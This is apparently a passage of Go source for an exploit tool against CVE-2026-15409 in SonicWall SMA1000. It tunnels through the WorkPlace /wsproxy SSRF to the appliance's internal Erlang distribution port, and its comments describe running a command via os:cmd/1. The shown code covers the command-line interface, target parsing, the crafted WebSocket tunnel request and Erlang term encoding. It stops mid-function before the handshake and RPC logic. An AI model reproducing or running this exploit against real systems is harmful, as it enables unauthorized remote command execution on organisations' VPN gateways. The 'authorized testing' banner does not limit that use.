// sma15409 is a single-target probe and one-command executor for CVE-2026-15409
// (SonicWall SMA1000 WorkPlace /wsproxy SSRF to the internal Erlang
// distribution RPC).
//
// By default it runs check mode: it upgrades /wsproxy and sends the first
// Erlang distribution packet (send_name -> ok), without a cookie or RPC.
// With exploit / -cmd it authenticates to the Erlang node, confirms
// erlang:node/0 via rex and runs one command through os:cmd/1.
package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/md5"
	"crypto/rand"
	"crypto/sha1"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"errors"
	"flag"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
)

const (
	defaultPort      = 443
	// Synthetic default used by the bundled Docker lab. For a real target pass
	// the node's cookie explicitly with -cookie.
	defaultCookie    = "sma_lab_cookie_9f3c7a1e5b2d4c60"
	defaultUserAgent = "SMA Connect Agent"

	wsGUID       = "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"
	maxWSPayload = 64 << 20

	etfVersion        = 131
	distFlags  uint64 = 0x01070F94
)

const asciiBanner = `███████╗███╗   ███╗ █████╗        ██╗███████╗██╗  ██╗ ██████╗  █████╗
██╔════╝████╗ ████║██╔══██╗      ███║██╔════╝██║  ██║██╔═████╗██╔══██╗
███████╗██╔████╔██║███████║█████╗╚██║███████╗███████║██║██╔██║╚██████║
╚════██║██║╚██╔╝██║██╔══██║╚════╝ ██║╚════██║╚════██║████╔╝██║ ╚═══██║
███████║██║ ╚═╝ ██║██║  ██║       ██║███████║     ██║╚██████╔╝ █████╔╝
╚══════╝╚═╝     ╚═╝╚═╝  ╚═╝       ╚═╝╚══════╝     ╚═╝ ╚═════╝  ╚════╝
`

func printBanner() {
	fmt.Println()
	fmt.Print(asciiBanner)
	fmt.Println()
}

// ---------------------------------------------------------------------------
// CLI

// singleTarget accepts exactly one target value; a second -t/-target is an error.
type singleTarget struct {
	value string
	set   bool
}

func (s *singleTarget) String() string { return s.value }

func (s *singleTarget) Set(v string) error {
	if s.set {
		return fmt.Errorf("only one target is allowed")
	}
	s.value = v
	s.set = true
	return nil
}

func normalizeBMID(v string) string {
	v = strings.TrimSpace(v)
	if v == "" {
		return "-3389" + randomHex(6)
	}
	if !strings.HasPrefix(v, "-3389") {
		return "-3389" + v
	}
	return v
}

func usage(w *os.File) {
	fmt.Fprintf(w, `sma15409 - CVE-2026-15409 SonicWall SMA1000 wsproxy SSRF / Erlang RPC

FOR AUTHORIZED TESTING ONLY!

Usage:
  sma15409 check   [options] -t TARGET
  sma15409 exploit [options] -t TARGET [-cmd CMD]
  sma15409 [options] -t TARGET

Target (exactly one):
  -t, -target VALUE      IP:PORT, IP, host:port, URL or [IPv6]:port
  -p, -port N            default port when omitted (default 443)
  -s, -scheme MODE       auto | http | https (default auto)
      -timeout SEC       per-connection/request timeout (default 15)
      -retries N         attempts per surface on transport errors, 1..10 (default 2)
      -no-color          disable ANSI colors
      -no-alt-ports      probe only the target port (skip the extra port-443 surface)
  -o, -output FILE       write the result to FILE as readable text

Tunnel options:
      -ws-path PATH      WorkPlace wsproxy path (default /wsproxy)
      -inner-host HOST   internal host supplied to wsproxy (default 0.0.0.0)
      -inner-port N      internal Erlang distribution port (default 1050)
      -service-type S    wsproxy serviceType (default SSH)
      -bm-id VALUE       bmID value; -3389 prefix added when missing (default -3389<random>)
      -cookie VALUE      Erlang distribution cookie
                         (default sma_lab_cookie_9f3c7a1e5b2d4c60, the lab value)
      -node-name NAME    client Erlang node name (default go_<pid>@127.0.0.1)
      -user-agent UA     User-Agent header (default "SMA Connect Agent")
      -origin URL        Origin header override (default auto)

Exploit option:
      -cmd CMD           run one command via os:cmd/1 after root context is confirmed

Target formats:
  192.0.2.10:443
  192.0.2.10
  sma.example.com
  sma.example.com:443
  https://sma.example.com
  [2001:db8::1]:443

URL targets accept http, https, ws (treated as http) and wss (treated as https).

Examples:
  sma15409 check -t 192.0.2.10
  sma15409 check -t https://sma.example.com -o result.txt
  sma15409 exploit -t 192.0.2.10
  sma15409 exploit -t 192.0.2.10 -cmd "id"
`)
}

func main() {
	os.Exit(run(os.Args[1:]))
}

func run(argv []string) int {
	printBanner()
	mode := ""
	if len(argv) > 0 && (argv[0] == "check" || argv[0] == "exploit") {
		mode = argv[0]
		argv = argv[1:]
	}

	fs := flag.NewFlagSet("sma15409", flag.ContinueOnError)
	fs.SetOutput(os.Stderr)
	fs.Usage = func() { usage(os.Stderr) }

	var (
		targetFlag  singleTarget
		port        int
		scheme      string
		timeoutSec  int
		retries     int
		noColor     bool
		noAltPorts  bool
		output      string
		wsPath      string
		innerHost   string
		innerPort   int
		serviceType string
		bmID        string
		cookie      string
		nodeName    string
		userAgent   string
		origin      string
		cmd         string
	)

	fs.Var(&targetFlag, "t", "")
	fs.Var(&targetFlag, "target", "")
	fs.IntVar(&port, "p", defaultPort, "")
	fs.IntVar(&port, "port", defaultPort, "")
	fs.StringVar(&scheme, "s", "auto", "")
	fs.StringVar(&scheme, "scheme", "auto", "")
	fs.IntVar(&timeoutSec, "timeout", 15, "")
	fs.IntVar(&retries, "retries", 2, "")
	fs.BoolVar(&noColor, "no-color", false, "")
	fs.BoolVar(&noAltPorts, "no-alt-ports", false, "")
	fs.StringVar(&output, "o", "", "")
	fs.StringVar(&output, "output", "", "")
	fs.StringVar(&wsPath, "ws-path", "/wsproxy", "")
	fs.StringVar(&innerHost, "inner-host", "0.0.0.0", "")
	fs.IntVar(&innerPort, "inner-port", 1050, "")
	fs.StringVar(&serviceType, "service-type", "SSH", "")
	fs.StringVar(&bmID, "bm-id", "", "")
	fs.StringVar(&cookie, "cookie", defaultCookie, "")
	fs.StringVar(&nodeName, "node-name", "", "")
	fs.StringVar(&userAgent, "user-agent", defaultUserAgent, "")
	fs.StringVar(&origin, "origin", "", "")
	fs.StringVar(&cmd, "cmd", "", "")

	if err := fs.Parse(argv); err != nil {
		if errors.Is(err, flag.ErrHelp) {
			return 0
		}
		return 2
	}
	if fs.NArg() > 0 {
		fmt.Fprintf(os.Stderr, "error: unexpected argument %q (pass the target with -t)\n", fs.Arg(0))
		return 2
	}

	if cmd != "" {
		mode = "exploit"
	}
	if mode == "" {
		mode = "check"
	}

	scheme = strings.ToLower(strings.TrimSpace(scheme))
	if scheme == "auto" {
		scheme = ""
	}
	if scheme != "" && scheme != "http" && scheme != "https" {
		fmt.Fprintf(os.Stderr, "error: invalid scheme %q (want auto, http or https)\n", scheme)
		return 2
	}
	if port < 1 || port > 65535 {
		fmt.Fprintln(os.Stderr, "error: port must be 1..65535")
		return 2
	}
	if innerPort < 1 || innerPort > 65535 {
		fmt.Fprintln(os.Stderr, "error: inner-port must be 1..65535")
		return 2
	}
	if timeoutSec < 1 || timeoutSec > 3600 {
		fmt.Fprintln(os.Stderr, "error: timeout must be 1..3600 seconds")
		return 2
	}
	if retries < 1 || retries > 10 {
		fmt.Fprintln(os.Stderr, "error: retries must be 1..10")
		return 2
	}
	if !targetFlag.set || strings.TrimSpace(targetFlag.value) == "" {
		fmt.Fprintln(os.Stderr, "error: target required (-t), exactly one target")
		return 2
	}

	wsPath = strings.TrimSpace(wsPath)
	if wsPath == "" {
		wsPath = "/wsproxy"
	}
	if !strings.HasPrefix(wsPath, "/") {
		wsPath = "/" + wsPath
	}
	if innerHost == "" {
		innerHost = "0.0.0.0"
	}
	if serviceType == "" {
		serviceType = "SSH"
	}
	if userAgent == "" {
		userAgent = defaultUserAgent
	}
	bmID = normalizeBMID(bmID)
	if strings.TrimSpace(nodeName) == "" {
		nodeName = fmt.Sprintf("go_%d@127.0.0.1", os.Getpid())
	}

	opt := Options{
		Mode:        mode,
		Timeout:     time.Duration(timeoutSec) * time.Second,
		Retries:     retries,
		Output:      output,
		NoColor:     noColor,
		NoAltPorts:  noAltPorts,
		WSPath:      wsPath,
		InnerHost:   innerHost,
		InnerPort:   innerPort,
		ServiceType: serviceType,
		BMID:        bmID,
		Cookie:      cookie,
		NodeName:    nodeName,
		UserAgent:   userAgent,
		Origin:      origin,
		Cmd:         cmd,
	}

	target, err := parseTarget(targetFlag.value, targetOptions{
		DefaultPort: port,
		Scheme:      scheme,
	})
	if err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n", err)
		return 2
	}

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	pal := newPalette(!colorEnabled(noColor))

	fmt.Printf("%s[*]%s %s mode  target=%s  timeout=%ds  retries=%d\n",
		pal.cyan, pal.reset, mode, target.Addr(), timeoutSec, retries)

	runner := NewRunner(ctx, opt)
	res, ts := runner.processTarget(target)
	if ts != nil {
		ts.close()
	}
	if err := report(opt, pal, res); err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n", err)
		return 2
	}
	return 0
}

// ---------------------------------------------------------------------------
// Target parsing (exactly one host per invocation)

type Target struct {
	Host   string
	Port   int
	Scheme string
}

func (t Target) Addr() string {
	return net.JoinHostPort(t.Host, strconv.Itoa(t.Port))
}

type targetOptions struct {
	DefaultPort int
	Scheme      string
}

func cleanHost(h string) string {
	h = strings.TrimSpace(h)
	h = strings.TrimPrefix(h, "[")
	h = strings.TrimSuffix(h, "]")
	return h
}

func schemeForPort(port int) string {
	if port == 80 {
		return "http"
	}
	return "https"
}

func parsePortStr(s string) (int, error) {
	p, err := strconv.Atoi(strings.TrimSpace(s))
	if err != nil || p < 1 || p > 65535 {
		return 0, fmt.Errorf("invalid port %q", s)
	}
	return p, nil
}

// isPrefixTail reports whether a "/..." suffix looks like a CIDR prefix length
// (0-128) or an IPv4 netmask rather than a URL path.
func isPrefixTail(tail string) bool {
	s := tail
	if i := strings.IndexByte(s, ':'); i >= 0 {
		s = s[:i]
	}
	if n, err := strconv.Atoi(s); err == nil && n >= 0 && n <= 128 {
		return true
	}
	ip := net.ParseIP(s)
	return ip != nil && ip.To4() != nil
}

// rejectRange rejects CIDR, wildcard and range expressions so that one
// invocation can never fan out over several addresses.
func rejectRange(rest string) error {
	if strings.Contains(rest, "*") {
		return fmt.Errorf("wildcards and ranges are not supported: %q (pass exactly one host)", rest)
	}
	hostPart := rest
	if i := strings.IndexByte(hostPart, '/'); i >= 0 {
		hostPart = hostPart[:i]
	}
	if i := strings.IndexByte(hostPart, '-'); i > 0 {
		if ip := net.ParseIP(strings.Trim(hostPart[:i], "[]")); ip != nil && ip.To4() != nil {
			return fmt.Errorf("IP ranges are not supported: %q (pass exactly one host)", rest)
		}
	}
	if i := strings.IndexByte(rest, '/'); i > 0 {
		if ip := net.ParseIP(strings.Trim(rest[:i], "[]")); ip != nil && isPrefixTail(rest[i+1:]) {
			return fmt.Errorf("CIDR ranges are not supported: %q (pass exactly one host)", rest)
		}
	}
	return nil
}

// parseTarget parses exactly one target token. Accepted forms:
//
//	192.0.2.10:443            host:port
//	192.0.2.10                host (default port)
//	sma.example.com:443       hostname:port
//	https://sma.example.com   URL (http/https/ws/wss, optional port)
//	[2001:db8::1]:443         IPv6 literal
func parseTarget(token string, opt targetOptions) (Target, error) {
	token = strings.TrimSpace(token)
	if token == "" {
		return Target{}, fmt.Errorf("empty target")
	}
	// One target per invocation: separators and whitespace mean the caller
	// tried to pass more than one value.
	if strings.ContainsAny(token, " \t\r\n,;") {
		return Target{}, fmt.Errorf("exactly one target is allowed, got %q", token)
	}

	scheme := ""
	explicitScheme := false
	rest := token
	if i := strings.Index(rest, "://"); i > 0 {
		scheme = strings.ToLower(rest[:i])
		switch scheme {
		case "ws":
			scheme = "http"
		case "wss":
			scheme = "https"
		}
		if scheme != "http" && scheme != "https" {
			return Target{}, fmt.Errorf("unsupported scheme %q", scheme)
		}
		explicitScheme = true
		rest = rest[i+3:]
	}
	if err := rejectRange(rest); err != nil {
		return Target{}, err
	}
	if i := strings.IndexAny(rest, "/?#"); i >= 0 {
		rest = rest[:i]
	}
	if rest == "" {
		return Target{}, fmt.Errorf("bad target %q: no host", token)
	}

	host, port, havePort, err := parseHostPort(rest, token)
	if err != nil {
		return Target{}, err
	}
	if !havePort {
		port = opt.DefaultPort
	}
	sc := ""
	if explicitScheme {
		sc = scheme
	}
	if opt.Scheme != "" {
		sc = opt.Scheme
	}
	if sc == "" {
		sc = schemeForPort(port)
	}
	return Target{Host: host, Port: port, Scheme: sc}, nil
}

// parseHostPort splits host[:port] or [v6][:port] and validates the host.
func parseHostPort(hostPart, token string) (string, int, bool, error) {
	if strings.HasPrefix(hostPart, "[") {
		end := strings.Index(hostPart, "]")
		if end < 0 {
			return "", 0, false, fmt.Errorf("bad IPv6 literal %q", token)
		}
		host := hostPart[1:end]
		if tail := hostPart[end+1:]; strings.HasPrefix(tail, ":") {
			p, err := parsePortStr(tail[1:])
			if err != nil {
				return "", 0, false, err
			}
			return host, p, true, nil
		}
		if tail := hostPart[end+1:]; tail != "" {
			return "", 0, false, fmt.Errorf("bad IPv6 literal %q", token)
		}
		return host, 0, false, nil
	}

	port := 0
	havePort := false
	if idx := strings.LastIndex(hostPart, ":"); idx > 0 && !strings.Contains(hostPart[:idx], ":") {
		p, err := parsePortStr(hostPart[idx+1:])
		if err != nil {
			return "", 0, false, err
		}
		hostPart = hostPart[:idx]
		port, havePort = p, true
	}
	host := cleanHost(hostPart)
	if host == "" {
		return "", 0, false, fmt.Errorf("empty host in %q", token)
	}
	if net.ParseIP(host) == nil {
		for i := 0; i < len(host); i++ {
			c := host[i]
			ok := (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '.' || c == '-' || c == '_'
			if !ok {
				return "", 0, false, fmt.Errorf("bad host %q in %q", host, token)
			}
		}
	}
	return host, port, havePort, nil
}

// ---------------------------------------------------------------------------
// Options, result, runner

type Options struct {
	Mode       string
	Timeout    time.Duration
	Retries    int
	Output     string
	NoColor    bool
	NoAltPorts bool

	WSPath      string
	InnerHost   string
	InnerPort   int
	ServiceType string
	BMID        string
	Cookie      string
	NodeName    string
	UserAgent   string
	Origin      string

	Cmd string
}

type Result struct {
	Target        string
	Status        string
	Surface       string
	Node          string
	PeerFlags     string
	PeerCreation  uint32
	Command       string
	CommandOutput string
	Detail        string
	Error         string
	ElapsedMs     int64
}

var legacyCipherSuites = []uint16{
	tls.TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256,
	tls.TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384,
	tls.TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,
	tls.TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,
	tls.TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA,
	tls.TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA,
	tls.TLS_RSA_WITH_AES_128_GCM_SHA256,
	tls.TLS_RSA_WITH_AES_256_GCM_SHA384,
	tls.TLS_RSA_WITH_AES_128_CBC_SHA,
	tls.TLS_RSA_WITH_AES_256_CBC_SHA,
}

type Runner struct {
	ctx context.Context
	opt Options
}

func NewRunner(ctx context.Context, opt Options) *Runner {
	return &Runner{ctx: ctx, opt: opt}
}

type surface struct {
	t     Target
	path  string
	label string
}

func (r *Runner) buildSurfaces(t Target) []surface {
	var out []surface
	seen := make(map[string]bool)
	add := func(tt Target, path, label string) {
		key := fmt.Sprintf("%s|%s", tt.Addr(), path)
		if seen[key] {
			return
		}
		seen[key] = true
		out = append(out, surface{t: tt, path: path, label: label})
	}

	paths := []string{r.opt.WSPath}
	for _, p := range []string{"/wsproxy", "/workplace/wsproxy"} {
		found := false
		for _, existing := range paths {
			if existing == p {
				found = true
				break
			}
		}
		if !found {
			paths = append(paths, p)
		}
	}

	for _, p := range paths {
		add(t, p, fmt.Sprintf("%s@%d", p, t.Port))
	}
	if !r.opt.NoAltPorts && t.Port != 443 {
		add(Target{Host: t.Host, Port: 443, Scheme: "https"}, r.opt.WSPath, fmt.Sprintf("%s@443", r.opt.WSPath))
	}
	return out
}

func (r *Runner) openTunnel(t Target, path string, innerPort int) (*WSTransport, error) {
	return r.openTunnelTo(t, path, r.opt.InnerHost, innerPort)
}

func (r *Runner) openTunnelTo(t Target, path, innerHost string, innerPort int) (*WSTransport, error) {
	attempts := r.opt.Retries
	if attempts < 1 {
		attempts = 1
	}
	var lastErr error
	for attempt := 0; attempt < attempts; attempt++ {
		if err := r.ctx.Err(); err != nil {
			return nil, err
		}
		tr, err := dialWSTunnel(r.ctx, t, path, innerHost, innerPort, r.opt)
		if err == nil {
			return tr, nil
		}
		lastErr = err
		var he *wsHTTPError
		if errors.As(err, &he) {
			return nil, err
		}
		if attempt+1 < attempts {
			select {
			case <-r.ctx.Done():
				return nil, r.ctx.Err()
			case <-time.After(time.Duration(attempt+1) * 250 * time.Millisecond):
			}
		}
	}
	if lastErr == nil {
		lastErr = errors.New("tunnel failed")
	}
	return nil, lastErr
}

func (r *Runner) processTarget(t Target) (Result, *targetSession) {
	start := time.Now()
	var res Result
	var ts *targetSession
	if r.opt.Mode == "check" {
		res = r.checkTarget(t)
	} else {
		res, ts = r.exploitTarget(t)
	}
	res.ElapsedMs = time.Since(start).Milliseconds()
	return res, ts
}

func hostHeader(t Target) string {
	h := t.Host
	if strings.Contains(h, ":") && !strings.HasPrefix(h, "[") {
		h = "[" + h + "]"
	}
	if (t.Scheme == "https" && t.Port == 443) || (t.Scheme == "http" && t.Port == 80) {
		return h
	}
	return net.JoinHostPort(t.Host, strconv.Itoa(t.Port))
}

func randomHex(n int) string {
	buf := make([]byte, n)
	if _, err := rand.Read(buf); err != nil {
		return fmt.Sprintf("%x", time.Now().UnixNano())[:2*n]
	}
	return hex.EncodeToString(buf)
}

// ---------------------------------------------------------------------------
// WebSocket client and SMA Connect Agent tunnel framing

var smaReadyFrame = []byte{0x0b, 0x00, 0x00, 0x00, 0x00}

type wsHTTPError struct {
	Status int
	Detail string
}

func (e *wsHTTPError) Error() string {
	if e.Detail != "" {
		return fmt.Sprintf("wsproxy HTTP %d: %s", e.Status, e.Detail)
	}
	return fmt.Sprintf("wsproxy HTTP %d", e.Status)
}

type WSTransport struct {
	conn     net.Conn
	br       *bufio.Reader
	timeout  time.Duration
	writeMu  sync.Mutex
	buf      []byte
	closed   bool
	peerName string
}

func dialWSTunnel(ctx context.Context, t Target, path, innerHost string, innerPort int, opt Options) (*WSTransport, error) {
	addr := t.Addr()
	dialer := &net.Dialer{Timeout: opt.Timeout, KeepAlive: 30 * time.Second}
	var (
		conn net.Conn
		err  error
	)
	if t.Scheme == "https" {
		td := &tls.Dialer{
			NetDialer: dialer,
			Config: &tls.Config{
				InsecureSkipVerify: true,
				MinVersion:         tls.VersionTLS10,
				CipherSuites:       legacyCipherSuites,
			},
		}
		conn, err = td.DialContext(ctx, "tcp", addr)
	} else {
		conn, err = dialer.DialContext(ctx, "tcp", addr)
	}
	if err != nil {
		return nil, err
	}

	deadline := time.Now().Add(opt.Timeout)
	_ = conn.SetDeadline(deadline)

	keyBytes := make([]byte, 16)
	if _, err := rand.Read(keyBytes); err != nil {
		conn.Close()
		return nil, err
	}
	key := base64.StdEncoding.EncodeToString(keyBytes)

	q := url.Values{}
	q.Set("bmID", opt.BMID)
	q.Set("serviceType", opt.ServiceType)
	q.Set("host", innerHost)
	q.Set("port", strconv.Itoa(innerPort))

	if !strings.HasPrefix(path, "/") {
		path = "/" + path
	}
	fullPath := path + "?" + q.Encode()

	origin := opt.Origin
	if origin == "" {
		origin = t.Scheme + "://" + hostHeader(t)
	}

	var req strings.Builder
	fmt.Fprintf(&req, "GET %s HTTP/1.1\r\n", fullPath)
	fmt.Fprintf(&req, "Host: %s\r\n", hostHeader(t))
	req.WriteString("Upgrade: websocket\r\n")
	req.WriteString("Connection: Upgrade\r\n")
	fmt.Fprintf(&req, "Sec-WebSocket-Key: %s\r\n", key)
	req.WriteString("Sec-WebSocket-Version: 13\r\n")
	req.WriteString("Sec-WebSocket-Protocol: binary\r\n")
	fmt.Fprintf(&req, "User-Agent: %s\r\n", opt.UserAgent)
	fmt.Fprintf(&req, "Origin: %s\r\n", origin)
	req.WriteString("\r\n")

	if _, err := conn.Write([]byte(req.String())); err != nil {
		conn.Close()
		return nil, err
	}

	br := bufio.NewReaderSize(conn, 32*1024)
	resp, err := http.ReadResponse(br, &http.Request{Method: http.MethodGet})
	if err != nil {
		conn.Close()
		return nil, fmt.Errorf("wsproxy handshake: %w", err)
	}
	if resp.StatusCode != http.StatusSwitchingProtocols {
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 512))
		resp.Body.Close()
		conn.Close()
		return nil, &wsHTTPError{Status: resp.StatusCode, Detail: snippet(string(body), 160)}
	}

	if accept := resp.Header.Get("Sec-WebSocket-Accept"); accept != "" {
		h := sha1.Sum([]byte(key + wsGUID))
		if accept != base64.StdEncoding.EncodeToString(h[:]) {
			conn.Close()
			return nil, errors.New("wsproxy handshake: bad Sec-WebSocket-Accept")
		}
	}

	_ = conn.SetDeadline(time.Time{})

	w := &WSTransport{conn: conn, br: br, timeout: opt.Timeout}
	w.consumeReadyFrame()
	return w, nil
}

func (w *WSTransport) consumeReadyFrame() {
	msg, err := w.readMessage(time.Second)
	if err == nil && len(msg) > 0 && !bytes.Equal(msg, smaReadyFrame) {
		w.buf = append(w.buf, msg...)
	}
}

func (w *WSTransport) writeFrame(opcode byte, payload []byte) error {
	w.writeMu.Lock()
	defer w.writeMu.Unlock()
	if w.closed {
		return errors.New("ws: closed")
	}
	if w.timeout > 0 {
		_ = w.conn.SetWriteDeadline(time.Now().Add(w.timeout))
	} else {
		_ = w.conn.SetWriteDeadline(time.Time{})
	}

	header := make([]byte, 0, 14)
	header = append(header, 0x80|opcode)
	n := len(payload)
	switch {
	case n <= 125:
		header = append(header, 0x80|byte(n))
	case n <= 65535:
		header = append(header, 0x80|126)
		header = binary.BigEndian.AppendUint16(header, uint16(n))
	default:
		header = append(header, 0x80|127)
		header = binary.BigEndian.AppendUint64(header, uint64(n))
	}
	var mask [4]byte
	if _, err := rand.Read(mask[:]); err != nil {
		return err
	}
	header = append(header, mask[:]...)

	frame := make([]byte, len(header)+n)
	copy(frame, header)
	for i := 0; i < n; i++ {
		frame[len(header)+i] = payload[i] ^ mask[i%4]
	}
	_, err := w.conn.Write(frame)
	return err
}

func (w *WSTransport) readFrame(timeout time.Duration) (fin bool, opcode byte, payload []byte, err error) {
	if timeout > 0 {
		_ = w.conn.SetReadDeadline(time.Now().Add(timeout))
	} else {
		_ = w.conn.SetReadDeadline(time.Time{})
	}
	var h [2]byte
	if _, err = io.ReadFull(w.br, h[:]); err != nil {
		return false, 0, nil, err
	}
	fin = h[0]&0x80 != 0
	opcode = h[0] & 0x0f
	masked := h[1]&0x80 != 0
	n := uint64(h[1] & 0x7f)
	switch n {
	case 126:
		var b [2]byte
		if _, err = io.ReadFull(w.br, b[:]); err != nil {
			return false, 0, nil, err
		}
		n = uint64(binary.BigEndian.Uint16(b[:]))
	case 127:
		var b [8]byte
		if _, err = io.ReadFull(w.br, b[:]); err != nil {
			return false, 0, nil, err
		}
		n = binary.BigEndian.Uint64(b[:])
	}
	if n > maxWSPayload {
		return false, 0, nil, fmt.Errorf("ws: frame too large (%d bytes)", n)
	}
	var mask [4]byte
	if masked {
		if _, err = io.ReadFull(w.br, mask[:]); err != nil {
			return false, 0, nil, err
		}
	}
	payload = make([]byte, n)
	if _, err = io.ReadFull(w.br, payload); err != nil {
		return false, 0, nil, err
	}
	if masked {
		for i := range payload {
			payload[i] ^= mask[i%4]
		}
	}
	return fin, opcode, payload, nil
}

func (w *WSTransport) readMessage(timeout time.Duration) ([]byte, error) {
	var (
		msg    []byte
		dataOp byte
	)
	for {
		fin, op, payload, err := w.readFrame(timeout)
		if err != nil {
			return nil, err
		}
		switch op {
		case 0x8:
			return nil, io.EOF
		case 0x9:
			_ = w.writeFrame(0xA, payload)
			continue
		case 0xA:
			continue
		case 0x1, 0x2:
			dataOp = op
			msg = append(msg[:0], payload...)
		case 0x0:
			if dataOp == 0 {
				continue
			}
			msg = append(msg, payload...)
		default:
			continue
		}
		if len(msg) > maxWSPayload {
			return nil, errors.New("ws: message too large")
		}
		if !fin {
			continue
		}
		if dataOp == 0x1 {
			if dec, derr := base64.StdEncoding.DecodeString(strings.TrimSpace(string(msg))); derr == nil {
				return dec, nil
			}
		}
		return append([]byte(nil), msg...), nil
	}
}

func (w *WSTransport) SendRaw(p []byte) error {
	encoded := base64.StdEncoding.EncodeToString(p)
	return w.writeFrame(0x1, []byte(encoded))
}

func (w *WSTransport) RecvExact(n int) ([]byte, error) {
	if n < 0 || n > maxWSPayload {
		return nil, fmt.Errorf("ws: bad read length %d", n)
	}
	for len(w.buf) < n {
		msg, err := w.readMessage(w.timeout)
		if err != nil {
			return nil, err
		}
		if len(w.buf)+len(msg) > maxWSPayload*2 {
			return nil, errors.New("ws: receive buffer limit exceeded")
		}
		w.buf = append(w.buf, msg...)
	}
	out := make([]byte, n)
	copy(out, w.buf[:n])
	w.buf = w.buf[n:]
	return out, nil
}

func (w *WSTransport) Close() error {
	if w.closed {
		return nil
	}
	_ = w.writeFrame(0x8, nil)
	w.closed = true
	return w.conn.Close()
}

// ---------------------------------------------------------------------------
// Erlang External Term Format, distribution handshake and rex RPC

var errCookieAuth = errors.New("erlang cookie authentication failed")

type ErlPID struct {
	Node     string
	Ident    uint32
	Serial   uint32
	Creation uint32
}

type ErlSession struct {
	tr           *WSTransport
	nodeName     string
	cookie       string
	PeerName     string
	PeerFlags    uint64
	PeerCreation uint32
}

func newErlSession(tr *WSTransport, cookie, nodeName string) *ErlSession {
	return &ErlSession{tr: tr, cookie: cookie, nodeName: nodeName}
}

func etfAtom(s string) []byte {
	b := []byte(s)
	if len(b) <= 255 {
		return append([]byte{119, byte(len(b))}, b...)
	}
	out := []byte{118, 0, 0}
	binary.BigEndian.PutUint16(out[1:3], uint16(len(b)))
	return append(out, b...)
}

func etfSmallInt(v byte) []byte { return []byte{97, v} }

func etfString(s string) ([]byte, error) {
	b := []byte(s)
	if len(b) > 65535 {
		return nil, fmt.Errorf("STRING_EXT payload too large: %d bytes", len(b))
	}
	out := []byte{107, 0, 0}
	binary.BigEndian.PutUint16(out[1:3], uint16(len(b)))
	return append(out, b...), nil
}

func etfBinary(b []byte) []byte {
	out := []byte{109, 0, 0, 0, 0}
	binary.BigEndian.PutUint32(out[1:5], uint32(len(b)))
	return append(out, b...)
}

func etfTuple(items ...[]byte) []byte {
	out := []byte{104, byte(len(items))}
	for _, it := range items {
		out = append(out, it...)
	}
	return out
}

func etfList(items ...[]byte) []byte {
	out := []byte{108, 0, 0, 0, 0}
	binary.BigEndian.PutUint32(out[1:5], uint32(len(items)))
	for _, it := range items {
		out = append(out, it...)
	}
	return append(out, 106)
}

func etfPid(node string, ident, serial, creation uint32) []byte {
	out := []byte{103}
	out = append(out, etfAtom(node)...)
	out = binary.BigEndian.AppendUint32(out, ident)
	out = binary.BigEndian.AppendUint32(out, serial)
	out = append(out, byte(creation))
	return out
}

func etfNeed(data []byte, off, n int) error {
	if off < 0 || n < 0 || off > len(data) || n > len(data)-off {
		return fmt.Errorf("etf: truncated at offset %d (need %d, have %d)", off, n, len(data)-off)
	}
	return nil
}

func decodeETF(data []byte, off int) (any, int, error) {
	if off >= len(data) {
		return nil, off, errors.New("etf: unexpected end of data")
	}
	tag := data[off]
	off++

	switch tag {
	case etfVersion:
		return decodeETF(data, off)

	case 97:
		if err := etfNeed(data, off, 1); err != nil {
			return nil, off, err
		}
		return int64(data[off]), off + 1, nil

	case 98:
		if err := etfNeed(data, off, 4); err != nil {
			return nil, off, err
		}
		return int64(int32(binary.BigEndian.Uint32(data[off:]))), off + 4, nil

	case 100, 118:
		if err := etfNeed(data, off, 2); err != nil {
			return nil, off, err
		}
		n := int(binary.BigEndian.Uint16(data[off:]))
		off += 2
		if err := etfNeed(data, off, n); err != nil {
			return nil, off, err
		}
		return string(data[off : off+n]), off + n, nil

	case 115:
		if err := etfNeed(data, off, 1); err != nil {
			return nil, off, err
		}
		n := int(data[off])
		off++
		if err := etfNeed(data, off, n); err != nil {
			return nil, off, err
		}
		return string(data[off : off+n]), off + n, nil

	case 119:
		if err := etfNeed(data, off, 1); err != nil {
			return nil, off, err
		}
		n := int(data[off])
		off++
		if err := etfNeed(data, off, n); err != nil {
			return nil, off, err
		}
		return string(data[off : off+n]), off + n, nil

	case 107:
		if err := etfNeed(data, off, 2); err != nil {
			return nil, off, err
		}
		n := int(binary.BigEndian.Uint16(data[off:]))
		off += 2
		if err := etfNeed(data, off, n); err != nil {
			return nil, off, err
		}
		return string(data[off : off+n]), off + n, nil

	case 109:
		if err := etfNeed(data, off, 4); err != nil {
			return nil, off, err
		}
		n := binary.BigEndian.Uint32(data[off:])
		off += 4
		if uint64(n) > uint64(len(data)-off) {
			return nil, off, fmt.Errorf("etf: binary length %d exceeds packet", n)
		}
		b := make([]byte, n)
		copy(b, data[off:off+int(n)])
		return b, off + int(n), nil

	case 106:
		return []any{}, off, nil

	case 104:
		if err := etfNeed(data, off, 1); err != nil {
			return nil, off, err
		}
		arity := int(data[off])
		off++
		vals := make([]any, 0, arity)
		for i := 0; i < arity; i++ {
			v, next, err := decodeETF(data, off)
			if err != nil {
				return nil, off, err
			}
			vals = append(vals, v)
			off = next
		}
		return vals, off, nil

	case 105:
		if err := etfNeed(data, off, 4); err != nil {
			return nil, off, err
		}
		arity := binary.BigEndian.Uint32(data[off:])
		off += 4
		if arity > 1<<20 {
			return nil, off, fmt.Errorf("etf: tuple arity too large: %d", arity)
		}
		vals := make([]any, 0, arity)
		for i := uint32(0); i < arity; i++ {
			v, next, err := decodeETF(data, off)
			if err != nil {
				return nil, off, err
